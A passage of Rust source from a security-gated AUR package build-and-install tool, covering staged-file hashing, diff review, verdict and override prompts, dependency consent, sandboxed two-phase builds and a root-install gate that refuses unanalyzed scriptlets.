        eprintln!("warning: could not write staged diff baseline for {pkg}: {e}");
    }
}

/// What the update loop planned for one package: the installed version,
/// and the AUR version seen at planning time (F4).
struct UpdateExpectation {
    installed: String,
    candidate: String,
}

async fn run_build_command(
    pkg: &str,
    install: bool,
    cfg: &Config,
    json: bool,
    noconfirm: bool,
) -> anyhow::Result<()> {
    // R3/D7 standalone exit contract (single build/install only; the
    // update batch keeps its own 0/1 aggregate in `update_flow`):
    // BLOCKED without override = 10, ANY declined prompt = 11,
    // UNKNOWN = 20 (reserved/unreachable, see `security.rs`).
    match build_or_install(pkg, install, cfg, json, noconfirm, None).await? {
        BuildOutcome::Built | BuildOutcome::Installed | BuildOutcome::VersionNowNotNewer => Ok(()),
        BuildOutcome::BlockedMissing(missing) => {
            eprintln!("BLOCKED: no override for {}.", missing.join(", "));
            eprintln!("use `lar override {pkg} --rule <id> --once|--version|--hash` after review.");
            std::process::exit(10);
        }
        BuildOutcome::Declined
        | BuildOutcome::SuspiciousDeclined
        | BuildOutcome::NetworkedRetryDeclined
        | BuildOutcome::RootGateDeclined => std::process::exit(11),
        BuildOutcome::DepsDeclined(list) => {
            eprintln!(
                "deps-declined: not installing missing build dependencies [{}] for {pkg}; \
                 aborting before any makepkg run",
                list.join(", ")
            );
            std::process::exit(11);
        }
        BuildOutcome::UnknownRefused => {
            // Reserved/unreachable (`decide()` never yields `Unknown`);
            // kept fail-closed so a future producer renumbers nothing.
            eprintln!("UNKNOWN: analysis unreliable; refusing (fail-closed).");
            std::process::exit(20);
        }
    }
}

/// Outcome of the G2 deps step (R3/D7): a consent decline is a
/// first-class outcome threaded to exit 11 on single build/install
/// (and to the historical per-package Failed accounting in `update`),
/// NOT an `Err` bail. AUR-only refusals and install failures stay `Err`.
enum DepsStep {
    Ready,
    /// User declined the deps-consent prompt (`deps-declined`); carries
    /// the missing repo deps that were not installed.
    Declined(Vec<String>),
}

/// G2 deps step (blueprint §2.3 step 0), prompting owned here: missing
/// deps come from `pacman -T` run as the user (never sandboxed); each
/// missing dep is probed for repo availability (`pacman -Si`); AUR-only
/// deps refuse labelled "install manually first"; missing repo deps need
/// consent (listing them) before the escalated `pacman -S --needed`. A
/// decline aborts before any makepkg run, labelled `deps-declined`.
/// `--noconfirm` counts as consent (the list is still printed), matching
/// every other prompt in this command path.
async fn ensure_build_deps(
    pkg: &str,
    deps: &[String],
    noconfirm: bool,
    json_mode: bool,
) -> anyhow::Result<DepsStep> {
    use lar_lib::pacman::{decide_missing_deps, deps_decision_label, DepsDecision};
    if deps.is_empty() {
        return Ok(DepsStep::Ready);
    }
    let missing = lar_lib::pacman::run_pacman_t(deps)
        .await
        .map_err(|e| anyhow::anyhow!("{e}"))?;
    if missing.is_empty() {
        return Ok(DepsStep::Ready);
    }
    let mut repo_missing: Vec<String> = Vec::new();
    let mut aur_only: Vec<String> = Vec::new();
    for dep in &missing {
        if lar_lib::pacman::repo_has_package(dep).await {
            repo_missing.push(dep.clone());
        } else {
            aur_only.push(dep.clone());
        }
    }
    match decide_missing_deps(&repo_missing, &aur_only) {
        DepsDecision::Ready => Ok(DepsStep::Ready),
        DepsDecision::RefuseAurOnly {
            repo_missing,
            aur_only,
        } => anyhow::bail!(
            "{}: build dependencies not in any repository: {}; \
             install manually first (AUR-only dependencies are never \
             installed by LAR), then retry. Repo deps also missing: [{}]; \
             refusing to build {pkg}",
            deps_decision_label(&decide_missing_deps(&repo_missing, &aur_only), false),
            aur_only.join(", "),
            repo_missing.join(", ")
        ),
        DepsDecision::InstallMissing(list) => {
            eprintln!("missing build dependencies for {pkg}: {}", list.join(", "));
            let consented = noconfirm
                || confirm("Install missing build dependencies with pacman -S --needed? [y/N] ");
            if !consented {
                // `deps-declined`: abort before any makepkg run as an
                // outcome, so the single command exits 11 and `update`
                // keeps its historical per-package accounting (R3/D7).
                return Ok(DepsStep::Declined(list));
            }
            lar_lib::pacman::install_deps_with_json_mode(&list, json_mode)
                .await
                .map_err(|e| anyhow::anyhow!("{e}"))?;
            Ok(DepsStep::Ready)
        }
    }
}

/// Recomputes the staged-set hash from the build dir's staged files
/// (PKGBUILD + every staged helper, by stage name — never `src/` or
/// `srcdest/` transfer artifacts) for the phase-boundary TOCTOU check.
fn recompute_staged_hash(
    dir: &std::path::Path,
    files: &[(aur::StagedFile, Vec<u8>)],
) -> anyhow::Result<String> {
    let pkgbuild = std::fs::read(dir.join("PKGBUILD"))?;
    let mut owned: Vec<(String, Vec<u8>)> = vec![("PKGBUILD".to_owned(), pkgbuild)];
    for (entry, _) in files {
        let content = std::fs::read(dir.join(&entry.stage_name))?;
        owned.push((entry.stage_name.clone(), content));
    }
    let entries: Vec<(&str, &[u8])> = owned
        .iter()
        .map(|(name, content)| (name.as_str(), content.as_slice()))
        .collect();
    Ok(analyzer::staged_set_hash(&entries))
}

/// The whole staged set as `(stage_name, bytes)`: PKGBUILD first,
/// then every staged helper in staging-plan order. This is both the
/// J2 diff input and the cached baseline shape.
fn staged_set(resolved: &AnalyzedPackage) -> Vec<(String, Vec<u8>)> {
    let mut set: Vec<(String, Vec<u8>)> =
        vec![("PKGBUILD".to_owned(), resolved.raw.as_bytes().to_vec())];
    for (entry, content) in &resolved.files {
        set.push((entry.stage_name.clone(), content.clone()));
    }
    set
}

/// Short prefix of the staged-set hash for review headers.
fn short_hash_prefix(hash: &str) -> String {
    hash.chars().take(12).collect()
}

/// J2/D5 review lines, computed from the resolved staged set before
/// `consult_reputation` moves `resolved.report` out: the staged file
/// list with the staged-set hash short prefix, plus the whole-tree
/// unified diff against the cached baseline ONLY when a baseline
/// exists (a first-ever build/install has nothing to diff against).
/// Printed by the caller once the staged set is known and before
/// every verdict prompt, so the user reviews exactly the set that
/// will be built.
fn staged_review_lines(pkg: &str, new_set: &[(String, Vec<u8>)], staged_hash: &str) -> Vec<String> {
    let short = short_hash_prefix(staged_hash);
    let mut lines: Vec<String> = vec![format!(
        "Staged-set for {pkg} (staged-set hash {short}\u{2026}):"
    )];
    for (name, bytes) in new_set.iter() {
        lines.push(format!("  {name} ({} bytes)", bytes.len()));
    }
    if let Some(baseline) = aur::read_cached_staged(pkg) {
        lines.push(format!(
            "Whole-tree diff vs cached baseline for {pkg} (new staged-set hash {short}\u{2026}):"
        ));
        let diff = aur::diff_staged_trees(&baseline, new_set);
        if diff.is_empty() {
            lines.push("  (no staged changes vs cached baseline)".to_owned());
        } else {
            lines.push(diff.trim_end_matches('\n').to_owned());
        }
    }
    lines
}

/// Emits review lines: stdout with the human report, or stderr in
/// `--json` mode so the single JSON document on stdout stays intact.
#[allow(
    clippy::print_stdout,
    clippy::print_stderr,
    reason = "build/install review output is user-facing CLI output (J2)"
)]
fn emit_review_lines(lines: &[String], json: bool) {
    for line in lines {
        if json {
            eprintln!("{line}");
        } else {
            println!("{line}");
        }
    }
}

/// Post-outcome audit wrapper (Generator M): runs the single-command
/// gated build/install, then writes exactly one outcome event when the
/// inner call produced an analyzed report (the pending snapshot).
/// Logging stays best-effort — `append` swallows every failure, so a
/// log problem can never change the command's result. Paths that bail
/// before analysis (security disabled, auth preflight, fetch failure)
/// have no report to describe and write no event. The update batch
/// logs through the same snapshot via [`build_only_logged`] and its
/// final per-package [`log_pending`] calls, so every built package is
/// logged exactly once there too.
async fn build_or_install(
    pkg: &str,
    install: bool,
    cfg: &Config,
    json: bool,
    noconfirm: bool,
    expectation: Option<&UpdateExpectation>,
) -> anyhow::Result<BuildOutcome> {
    let mut pending: Option<PendingLog> = None;
    let result = build_or_install_gated(
        pkg,
        install,
        cfg,
        json,
        noconfirm,
        expectation,
        &mut pending,
    )
    .await;
    if let Some(ctx) = &pending {
        let outcome = result.as_ref().ok();
        let (build_outcome, install_outcome) = outcome_labels2(outcome, install, ctx);
        log_pending(ctx, build_outcome, install_outcome);
    }
    result
}

/// Single-command install step (Generator N split): the build-only
/// core ([`build_package_core`]) followed, for `lar install`, by the
/// Generator I root gate and the single-package `pacman -U` — exactly
/// the historical sequence, gates, prompts, and bail messages. The
/// staged-cache baseline is written only after the build (build-only)
/// or the install (install) succeeds.
#[allow(
    clippy::too_many_arguments,
    reason = "build flow parameters plus the M pending-log sink"
)]
async fn build_or_install_gated(
    pkg: &str,
    install: bool,
    cfg: &Config,
    json: bool,
    noconfirm: bool,
    expectation: Option<&UpdateExpectation>,
    pending: &mut Option<PendingLog>,
) -> anyhow::Result<BuildOutcome> {
    if !cfg.security.enabled {
        anyhow::bail!("security disabled in config; refusing to build (fail-closed)");
    }
    // Authenticate before doing any work when this command will install
    // (F13): a non-tty failure then costs nothing and says so plainly.
    // (The update batch does not preflight per package; it preflights
    // once, at its single install transaction.)
    if install {
        lar_lib::pacman::preflight_auth_with_json_mode(json)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?;
    }
    match build_package_core(pkg, cfg, json, noconfirm, expectation, pending, None, true).await? {
        BuildPhaseOutcome::Built(built) => {
            let outcome = if install {
                if !enforce_root_gate(&built, noconfirm, pending)? {
                    // Declined at the fresh root confirmation: the old
                    // bail skipped the cache write below, and so does
                    // this early return (exit 11 standalone, R3/D7).
                    return Ok(BuildOutcome::RootGateDeclined);
                }
                lar_lib::pacman::install_with_json_mode(&built.artifacts, json)
                    .await
                    .map_err(|e| anyhow::anyhow!("{e}"))?;
                BuildOutcome::Installed
            } else {
                BuildOutcome::Built
            };
            write_staged_cache(pkg, &built.baseline_set);
            Ok(outcome)
        }
        other => Ok(map_phase_outcome(&other)),
    }
}

/// Generator I root gate for a single install (unchanged prompts and
/// refusals): per-artifact fresh confirmation when findings are
/// present (`--noconfirm` never skips it), outright refusal on a
/// scriptlet mismatch or an unanalyzed new scriptlet. Returns
/// `Ok(true)` to proceed, `Ok(false)` when the user declined the fresh
/// confirmation (threaded to exit 11 standalone, R3/D7), and bails on
/// refusal, in both cases with the pending hints set (build `ok`,
/// install `declined`/`blocked`); the staged-cache write is never
/// reached on either, so a refused/declined install leaves the
/// baseline untouched.
fn enforce_root_gate(
    built: &BuiltPackage,
    noconfirm: bool,
    pending: &mut Option<PendingLog>,
) -> anyhow::Result<bool> {
    for report in &built.reports {
        use lar_lib::package::GateDecision;
        match lar_lib::package::gate_decision(report, noconfirm) {
            GateDecision::Pass => {}
            GateDecision::ConfirmRequired => {
                let prompt = format!(
                    "Install {} as root? It ships setuid/setgid/capability \
                     paths or sensitive payloads listed above [y/N] ",
                    report.artifact.display()
                );
                if !confirm(&prompt) {
                    // M: build succeeded, install was declined here.
                    if let Some(p) = pending.as_mut() {
                        p.build_hint = Some("ok".to_owned());
                        p.install_hint = Some("declined".to_owned());
                    }
                    eprintln!(
                        "root-gate-declined: not installing {} (declined at the \
                         fresh root confirmation); nothing installed; \
                         artifact kept at {}",
                        report.artifact.display(),
                        report.artifact.display()
                    );
                    return Ok(false);
                }
            }
            GateDecision::RefuseScriptletMismatch {
                embedded_sha256,
                staged_sha256,
            } => {
                // M: build succeeded, install refused (blocked) here.
                if let Some(p) = pending.as_mut() {
                    p.build_hint = Some("ok".to_owned());
                    p.install_hint = Some("blocked".to_owned());
                }
                anyhow::bail!(
                    "root-gate-refused: embedded .INSTALL in {} does not match the \
                     analyzed staged .install (embedded sha256 {embedded_sha256} != \
                     staged sha256 {staged_sha256}); refusing to install, \
                     nothing installed; artifact(s): {}",
                    report.artifact.display(),
                    built
                        .artifacts
                        .iter()
                        .map(|a| a.display().to_string())
                        .collect::<Vec<_>>()
                        .join(", ")
                );
            }
            GateDecision::RefuseNewScriptlet { embedded_sha256 } => {
                // M: build succeeded, install refused (blocked) here.
                if let Some(p) = pending.as_mut() {
                    p.build_hint = Some("ok".to_owned());
                    p.install_hint = Some("blocked".to_owned());
                }
                anyhow::bail!(
                    "root-gate-refused: {} embeds a .INSTALL scriptlet (sha256 \
                     {embedded_sha256}) that was never analyzed (no staged \
                     .install in the analyzed set); refusing to install, \
                     nothing installed; artifact(s): {}",
                    report.artifact.display(),
                    built
                        .artifacts
                        .iter()
                        .map(|a| a.display().to_string())
                        .collect::<Vec<_>>()
                        .join(", ")
                );
            }
        }
    }
    Ok(true)
}

/// Batch-flow build wrapper (Generator N): runs the build-only core
/// and owns its audit logging. A completed build is NOT logged yet —
/// its install outcome is only known after the batch summary confirm
/// and the single transaction, so the pending snapshot moves into the
/// [`BuiltPackage`] for `update_flow` to log at that point (exactly
/// one event per package). Every other outcome logs immediately.
#[allow(
    clippy::too_many_arguments,
    reason = "build flow parameters plus the D6 report sink"
)]
async fn build_only_logged(
    pkg: &str,
    cfg: &Config,
    json: bool,
    noconfirm: bool,
    expectation: Option<&UpdateExpectation>,
    retain_dir: Option<&std::path::Path>,
    report_sink: &mut Option<lar_lib::security::AnalysisReport>,
) -> anyhow::Result<BuildPhaseOutcome> {
    let mut pending: Option<PendingLog> = None;
    // D6(1): in `--json` update mode the core must NOT print this
    // package's report to stdout (the batch emits one document at the
    // end, embedding the captured report); in text mode the human
    // report prints exactly as before.
    let result = build_package_core(
        pkg,
        cfg,
        json,
        noconfirm,
        expectation,
        &mut pending,
        retain_dir,
        !json,
    )
    .await;
    // D6(1): hand the analyzed report to the batch caller on every
    // path (built, declined/blocked, or error after analysis).
    if let Some(ctx) = &pending {
        *report_sink = ctx.report.clone();
    }
    match result {
        Ok(BuildPhaseOutcome::Built(mut built)) => {
            built.pending = pending.take();
            Ok(BuildPhaseOutcome::Built(built))
        }
        Ok(other) => {
            if let Some(ctx) = &pending {
                let mapped = map_phase_outcome(&other);
                let (build_outcome, install_outcome) = outcome_labels2(Some(&mapped), false, ctx);
                log_pending(ctx, build_outcome, install_outcome);
            }
            Ok(other)
        }
        Err(e) => {
            if let Some(ctx) = &pending {
                let (build_outcome, install_outcome) = outcome_labels2(None, false, ctx);
                log_pending(ctx, build_outcome, install_outcome);
            }
            Err(e)
        }
    }
}

/// Build-only core (Generator N split, no install): resolve/stage/
/// analyze, the staged-set diff review lines, reputation + age gates,
/// the verdict gates and their prompts, deps consent, the two-phase
/// build, artifact validation, artifact digest, and Generator I
/// inspection (reports recorded in the returned [`BuiltPackage`],
/// findings printed — no gate decision, no prompt, no install, no
/// cache write). Reused by single `build`/`install` (which add their
/// gate/install steps on top) and by the update batch. When
/// `retain_dir` is given (batch), validated artifacts are copied
/// there first and the retained paths are what gets inspected and
/// later installed.
#[allow(
    clippy::too_many_arguments,
    reason = "build flow parameters plus the M pending-log sink and the N retain dir"
)]
async fn build_package_core(
    pkg: &str,
    cfg: &Config,
    json: bool,
    noconfirm: bool,
    expectation: Option<&UpdateExpectation>,
    pending: &mut Option<PendingLog>,
    retain_dir: Option<&std::path::Path>,
    emit_report: bool,
) -> anyhow::Result<BuildPhaseOutcome> {
    if !cfg.security.enabled {
        anyhow::bail!("security disabled in config; refusing to build (fail-closed)");
    }
    let resolved = resolve_and_analyze(pkg, cfg).await?;
    // M: snapshot now so every later exit (including the F4 early
    // return below and every bail) can be logged by the wrapper with
    // the analyzed report's facts; refreshed after consultation.
    *pending = Some(PendingLog::new(
        pkg,
        &resolved.version,
        &resolved.report,
        backend_label(cfg),
    ));
    // F4: on the update path, revalidate against the installed version.
    // The version seen at planning time may be stale by now (the window
    // includes diff fetches and unbounded prompt time); building a
    // now-not-newer version would silently downgrade via `pacman -U`.
    if let Some(exp) = expectation {
        if !aur::update_still_newer(&resolved.version, &exp.installed) {
            return Ok(BuildPhaseOutcome::VersionNowNotNewer(
                resolved.version.clone(),
            ));
        }
        if resolved.version != exp.candidate {
            eprintln!(
                "update: {pkg} version changed since planning ({} -> {}); \
                 building the resolved version",
                exp.candidate, resolved.version
            );
        }
    }
    // J2: the staged set + review lines are computed before
    // `consult_reputation` moves `report` out of `resolved`;
    // `baseline_set` is reused for the post-success cache write.
    let baseline_set = staged_set(&resolved);
    let review_lines = staged_review_lines(pkg, &baseline_set, &resolved.staged_hash);
    let consulted = consult_reputation(
        pkg,
        &resolved.version,
        &resolved.staged_hash,
        resolved.report,
        cfg,
    )
    .await;
    // D4 (adopted): required mode refuses the BUILD here (named cause).
    // F6: on the single-package `--json` path (`emit_report`) this bail
    // precedes `print_report`, so emit the one early-error document
    // first; the update batch (`emit_report == false`) instead folds
    // the refusal into its per-package accounting and its single batch
    // document at the end — a second document here would break it.
    if let Err(e) = enforce_reputation_required(pkg, cfg, &consulted) {
        if json && emit_report {
            print_json_error(&e.to_string())?;
        }
        return Err(e);
    }
    let report = consulted.report;
    // D6(1): single build/install prints the report here (the one
    // JSON document, or human text); the update batch in `--json`
    // mode suppresses it — the report is captured in the pending
    // snapshot and embedded in the batch document instead. Text-mode
    // update keeps printing the human report per package.
    if emit_report {
        print_report(&report, &resolved.version, json, Some(&resolved.info))?;
    }
    // M: refresh the pending snapshot with the post-consultation
    // report (reputation merge may have changed verdict/rules). The
    // wrapper writes the event after the outcome is known — the old
    // gate-time `log_report` here is gone for the build path.
    if let Some(p) = pending.as_mut() {
        p.refresh(&report);
    }
    // J2 (D5): staged-set list + hash always; whole-tree diff vs the
    // cached baseline only when a baseline exists. Runs on the single
    // build/install path and the update path alike (the update loop
    // previously printed a PKGBUILD-only positional diff from a
    // separate fetch; this diffs the set actually being built).
    emit_review_lines(&review_lines, json);
    // D3 (adopted): minimum-release-age gate. Refusing here (an Err)
    // means no build/install; in the update loop the generic Err arm
    // counts the package failed and continues. Age is displayed above
    // regardless of this knob (print_report trust lines).
    let now = lar_lib::reputation::now_unix();
    if lar_lib::reputation::release_too_new(&resolved.info, cfg, now, resolved.has_vcs_source) {
        let age_days = resolved
            .info
            .last_modified
            .map(|ts| now.saturating_sub(ts) / 86_400)
            .unwrap_or(0);
        let modified = resolved
            .info
            .last_modified
            .map_or_else(|| "?".to_owned(), |ts| ts.to_string());
        anyhow::bail!(
            "refusing {pkg}: release too new (age {age_days}d < \
             network.min_release_age_days={}d, modified {modified}); \
             refusing to build (minimum release age)",
            cfg.network.min_release_age_days
        );
    }
    match report.verdict {
        Verdict::Blocked => {
            // One override covers a rule, not every span it fires at (H1).
            let stored = lar_lib::overrides::load().map_err(|e| {
                anyhow::anyhow!("could not load overrides for {pkg}: {e}; refusing (fail-closed)")
            })?;
            let plan = lar_lib::security::plan_blocked_overrides(
                &report.findings,
                pkg,
                &resolved.version,
                &report.input_hash,
                &stored,
            );
            if !plan.satisfied() {
                // F8/F15 migration note: ANY stored hash override for
                // this rule that differs from the current staged-set
                // hash (pre-v2 PKGBUILD-only, or an older staged set)
                // can never match; say so instead of a bare "no
                // override".
                for rule in &plan.missing {
                    if lar_lib::overrides::has_mismatched_hash_override(
                        &stored,
                        pkg,
                        rule,
                        &report.input_hash,
                    ) {
                        eprintln!(
                            "note: a stored --hash override for {pkg}/{rule} does not match \
                             the current staged-set hash (it binds a previous staged set \
                             and is ignored); re-issue with the printed hash"
                        );
                    }
                }
                return Ok(BuildPhaseOutcome::BlockedMissing(plan.missing));
            }
            // Ask before spending a one-shot override; a declined prompt must
            // leave it in place for the next attempt (H2).
            let confirmed = noconfirm || confirm("Proceed with overridden BLOCK findings? [y/N] ");
            if !confirmed {
                return Ok(BuildPhaseOutcome::Declined);
            }
            // A failed consume rewrite leaves the entry on disk and must not
            // proceed as if it were spent (fail-closed, F9): refuse to build.
            for id in plan.to_consume(confirmed) {
                match lar_lib::overrides::consume_once(pkg, &id) {
                    Ok(true) => {}
                    Ok(false) => anyhow::bail!(
                        "once override for {pkg} rule {id} disappeared before it could \
                         be consumed; refusing (fail-closed)"
                    ),
                    Err(e) => anyhow::bail!(
                        "could not consume once override for {pkg} rule {id}: {e}; \
                         refusing (fail-closed)"
                    ),
                }
            }
        }
        Verdict::Suspicious => {
            if cfg.security.review_requires_confirm()
                && !noconfirm
                && !confirm("Proceed despite SUSPICIOUS findings? [y/N] ")
            {
                return Ok(BuildPhaseOutcome::SuspiciousDeclined);
            }
        }
        Verdict::Unknown => return Ok(BuildPhaseOutcome::UnknownRefused),
        Verdict::Analyzed | Verdict::Verified => {
            let prompt = format!("Build this package ({pkg} {})? [y/N] ", resolved.version);
            if !noconfirm && !confirm(&prompt) {
                return Ok(BuildPhaseOutcome::Declined);
            }
        }
    }
    if let Some(e) = &resolved.staged_error {
        anyhow::bail!("cannot stage files for {pkg}: {e}; refusing to build (fail-closed)");
    }
    // G2 step 0 (deps): consent + `pacman -S --needed` happen here, before
    // any makepkg run. A decline aborts labelled `deps-declined` as the
    // threaded `DepsDeclined` outcome (exit 11 standalone, R3/D7; the
    // update batch maps it to its historical per-package accounting).
    // M: a deps refusal `Err` keeps the historical `declined` hint so the
    // post-outcome event says `declined`, not `failed`.
    match ensure_build_deps(pkg, &resolved.build_depends, noconfirm, json).await {
        Ok(DepsStep::Ready) => {}
        Ok(DepsStep::Declined(list)) => {
            return Ok(BuildPhaseOutcome::DepsDeclined(list));
        }
        Err(e) => {
            if let Some(p) = pending.as_mut() {
                p.build_hint = Some("declined".to_owned());
            }
            return Err(e);
        }
    }
    let dir = tempfile::tempdir()?;
    std::fs::write(dir.path().join("PKGBUILD"), &resolved.raw)?;
    for (entry, content) in &resolved.files {
        let dest = dir.path().join(&entry.stage_name);
        if let Some(parent) = dest.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::write(&dest, content)?;
    }
    // TOCTOU: anything changed between analysis and build voids it. This
    // now covers every staged helper, not just the PKGBUILD.
    let staged_pkgbuild = std::fs::read_to_string(dir.path().join("PKGBUILD"))?;
    if staged_pkgbuild != resolved.raw {
        anyhow::bail!("PKGBUILD changed between analysis and build; refusing (fail-closed)");
    }
    for (entry, content) in &resolved.files {
        let back = std::fs::read(dir.path().join(&entry.stage_name))?;
        if &back != content {
            anyhow::bail!(
                "staged file {} changed between analysis and build; refusing (fail-closed)",
                entry.stage_name
            );
        }
    }
    let backend =
        lar_lib::sandbox::Backend::from_config(&cfg.build).map_err(|e| anyhow::anyhow!("{e}"))?;
    if matches!(backend, lar_lib::sandbox::Backend::Direct) {
        eprintln!("WARNING: UNSANDBOXED BUILD — untrusted build code runs with your privileges. Environment is scrubbed, but files and network are NOT contained. Set build.backend=bwrap to contain writes.");
    }
    // G2 two-phase flow (blueprint §2.3, D2 adopted). `build.offline`
    // (default true) selects it; false is one labelled NETWORKED build
    // (deps step above still ran; no `-s` anywhere). Phase outcomes are
    // labelled via `PhaseOutcome`; nothing below installs on a failure
    // outcome, and the diff cache is written only after success (F17).
    use lar_lib::makepkg::PhaseOutcome;
    let artifacts = if cfg.build.offline {
        if matches!(backend, lar_lib::sandbox::Backend::Direct) {
            eprintln!("{}", lar_lib::makepkg::direct_offline_warning());
        }
        // Phase 1 (networked, scrubbed env): fetch + verify sources.
        let phase1 = lar_lib::makepkg::verifysource(dir.path(), &backend, json)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?;
        if phase1 != PhaseOutcome::Fetched {
            if matches!(phase1, PhaseOutcome::IntegrityFailed(_)) {
                anyhow::bail!(
                    "integrity-failed: source fetch/verification failed in phase 1 \
                     for {pkg} (output above); hard stop \u{2014} no retry, no offline build, \
                     nothing installed"
                );
            }
            anyhow::bail!(
                "{}: phase 1 (--verifysource) failed for {pkg} (output above); \
                 refusing (no phase 2, nothing installed)",
                phase1.label()
            );
        }
        // TOCTOU: re-hash the staged set as it stands after phase 1.
        let recomputed = recompute_staged_hash(dir.path(), &resolved.files)?;
        lar_lib::makepkg::verify_staged_hash(&resolved.staged_hash, &recomputed)
            .map_err(|e| anyhow::anyhow!("{e}"))?;
        // Phase 2 (offline): bwrap `--unshare-net`; direct by convention.
        let phase2 = lar_lib::makepkg::build_attempt(dir.path(), &backend, true, json)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?;
        match phase2 {
            PhaseOutcome::OfflineBuilt => lar_lib::makepkg::collect_artifacts(
                dir.path(),
                &backend,
                &resolved.expected_artifacts,
            )
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?,
            PhaseOutcome::NeedsNetwork(_) => {
                eprintln!(
                    "needs-network: offline build needs network inside build(); \
                     sources are verified, but this package fetches during build."
                );
                let accept = noconfirm || confirm("Retry as a labelled NETWORKED build? [y/N] ");
                if !accept {
                    // Declined prompt: threaded outcome (exit 11
                    // standalone, R3/D7; audit-logged `declined` via the
                    // outcome mapping, as the old bail+hint recorded).
                    // The abort line is printed here because neither
                    // caller re-prints the old bail message.
                    eprintln!(
                        "needs-network: declining labelled NETWORKED retry for {pkg}; \
                         aborting (nothing installed, cache untouched)"
                    );
                    return Ok(BuildPhaseOutcome::NetworkedRetryDeclined);
                }
                eprintln!("{}", lar_lib::makepkg::networked_banner());
                match lar_lib::makepkg::build_attempt(dir.path(), &backend, false, json)
                    .await
                    .map_err(|e| anyhow::anyhow!("{e}"))?
                {
                    PhaseOutcome::Built => lar_lib::makepkg::collect_artifacts(
                        dir.path(),
                        &backend,
                        &resolved.expected_artifacts,
                    )
                    .await
                    .map_err(|e| anyhow::anyhow!("{e}"))?,
                    other => anyhow::bail!(
                        "{}: labelled NETWORKED retry failed for {pkg} (output above); \
                         nothing installed",
                        other.label()
                    ),
                }
            }
            PhaseOutcome::IntegrityFailed(_) => anyhow::bail!(
                "integrity-failed: offline build failed integrity checks for {pkg} \
                 (output above) after phase 1 passed; hard stop \u{2014} no retry, \
                 nothing installed"
            ),
            PhaseOutcome::DepsMissing(deps) => anyhow::bail!(
                "deps-missing: dependencies still missing at offline build: [{}] for \
                 {pkg}; install them first (see the deps prompt above), nothing installed",
                deps.join(", ")
            ),
            other => anyhow::bail!(
                "{}: offline build failed for {pkg} (makepkg output above); \
                 nothing installed",
                other.label()
            ),
        }
    } else {
        eprintln!("{}", lar_lib::makepkg::networked_banner());
        match lar_lib::makepkg::build_attempt(dir.path(), &backend, false, json)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?
        {
            PhaseOutcome::Built => lar_lib::makepkg::collect_artifacts(
                dir.path(),
                &backend,
                &resolved.expected_artifacts,
            )
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?,
            other => anyhow::bail!(
                "{}: NETWORKED build failed for {pkg} (makepkg output above); \
                 nothing installed",
                other.label()
            ),
        }
    };
    // Generator N: the update batch retains validated artifacts out
    // of the throwaway build dir (which may not outlive the build
    // phase); the retained copies are then digested, inspected, and
    // eventually installed, so what was inspected is what installs.
    let artifacts = match retain_dir {
        Some(dest) => lar_lib::makepkg::retain_artifacts(&artifacts, dest).map_err(|e| {
            anyhow::anyhow!(
                "could not retain built artifacts for {pkg} in {}: {e}",
                dest.display()
            )
        })?,
        None => artifacts,
    };
    // M: artifact digest for the post-outcome event — file names plus
    // bytes through the staged-set recipe. Best-effort for logging:
    // a read failure (or an empty artifact list) leaves the field
    // unset instead of failing an otherwise successful build.
    // F10: this digest is also carried on the BuiltPackage for the
    // retained-artifact re-verification at the batch install decision.
    let mut artifact_digest: Option<String> = None;
    if !artifacts.is_empty() {
        let mut entries: Vec<(String, Vec<u8>)> = Vec::new();
        let mut readable = true;
        for a in &artifacts {
            match std::fs::read(a) {
                Ok(bytes) => entries.push((
                    a.file_name()
                        .map(|n| n.to_string_lossy().into_owned())
                        .unwrap_or_else(|| a.display().to_string()),
                    bytes,
                )),
                Err(_) => {
                    readable = false;
                    break;
                }
            }
        }
        if readable {
            let digest = lar_lib::package::artifacts_digest(&entries);
            if let Some(p) = pending.as_mut() {
                p.artifact_sha256 = Some(digest.clone());
            }
            artifact_digest = Some(digest);
        }
    }
    // Generator I inspection (recorded, not gated here): inspect every
    // validated artifact as the user (no scriptlet execution) after
    // `validate_artifacts` inside `collect_artifacts`, print the
    // summary, and record the reports in the returned `BuiltPackage`.
    // Gate enforcement is the caller's step: a single `lar install`
    // applies [`enforce_root_gate`] (fresh confirm for findings —
    // `--noconfirm` does not skip it — and outright refusal on a
    // scriptlet mismatch/new scriptlet); the update batch records
    // refusals as per-package failures and covers findings with its
    // single summary confirm. Inspection failure fails closed here on
    // every path. No install and no staged-cache write happen in the
    // core: both are the caller's, after their gate passes.
    let mut reports = Vec::new();
    for artifact in &artifacts {
        let report =
            lar_lib::package::inspect_artifact(artifact, resolved.staged_install.as_deref())
                .await
                .map_err(|e| {
                    anyhow::anyhow!(
                        "artifact inspection failed for {}: {e}; refusing (fail-closed)",
                        artifact.display()
                    )
                })?;
        for line in lar_lib::package::summary_lines(&report) {
            eprintln!("{}", redact(&line));
        }
        reports.push(report);
    }
    Ok(BuildPhaseOutcome::Built(Box::new(BuiltPackage {
        package: pkg.to_owned(),
        artifacts,
        reports,
        baseline_set,
        retained_dir: retain_dir.map(std::path::Path::to_path_buf),
        vcs_head: None,
        pkgbuild_hash: analyzer::staged_set_hash(&[("PKGBUILD", resolved.raw.as_bytes())]),
        vcs_repo_url: resolved.vcs_repo_url.clone(),
        artifact_digest,
        pending: None,
        _build_dir: dir,
    })))
}

// Full staged analysis (PKGBUILD plus helpers). Returns the report and
// the resolved AUR version for display. Deliberately does NOT write the
// diff cache: only a consented, successful build/install may become the
// next diff baseline (F17).
async fn inspect_package(
    package: &str,
    cfg: &Config,
) -> anyhow::Result<(lar_lib::security::AnalysisReport, String, aur::AurPackage)> {
    let resolved = resolve_and_analyze(package, cfg).await?;
    let version = resolved.version.clone();
    let info = resolved.info.clone();
    let consulted = consult_reputation(
        package,
        &resolved.version,
        &resolved.staged_hash,
        resolved.report,
        cfg,
    )
    .await;
    // Inspection is display-only: required mode warns here (a build
    // would refuse, see `enforce_reputation_required`) but the local
    // report still prints.
    note_reputation_required_for_inspect(package, cfg, &consulted);
    Ok((consulted.report, version, info))
}

/// Outcome of one `consult_reputation` call, for the required-mode gate:
/// the (possibly merged) report, how the consultation ended, and — for a
/// failed attempt — the named cause.
struct ConsultedReputation {
    report: lar_lib::security::AnalysisReport,
